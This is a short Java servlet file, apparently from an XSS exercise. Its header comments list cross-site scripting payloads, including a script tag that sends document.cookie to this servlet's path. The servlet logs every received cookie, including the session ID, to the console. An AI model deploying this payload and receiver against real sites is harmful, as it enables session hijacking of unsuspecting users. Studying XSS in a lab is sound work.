import java.io.IOException;
import jakarta.servlet.annotation.WebServlet;
import jakarta.servlet.http.Cookie;
import jakarta.servlet.http.HttpServlet;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;
//<script> fetch('/task/CookieReceiverServlet', {   method: 'POST',   credentials: 'include',   body: document.cookie }); </script>
//<img src=x onerror=alert(1)>
//<a href="javascript:alert(1)">Click</a>
//<div style="background:url(javascript:alert(1))">
//input.replaceAll("[^A-Za-z0-9 _.-]", "");


@WebServlet("/CookieReceiverServlet")
public class CookieReceiverServlet extends HttpServlet {
    private static final long serialVersionUID = 1L;
    @Override
    protected void doPost(HttpServletRequest req, HttpServletResponse resp) throws IOException {

    	String  sessionIdFromCookie = null;
        Cookie[] cookies = req.getCookies();
        if (cookies != null) {
            System.out.println("=== Cookies Received ===");
            for (Cookie c : cookies) {
                System.out.println(c.getName() + " = " + c.getValue());
                if ("JSESSIONID".equalsIgnoreCase(c.getName())) {
                    sessionIdFromCookie = c.getValue();
                }
            }
        } else {
            System.out.println("No cookies received.");
        }

        System.out.println("Session ID from cookie: " + sessionIdFromCookie);
        }
    @Override
    protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        doPost(req, resp);
    }
}
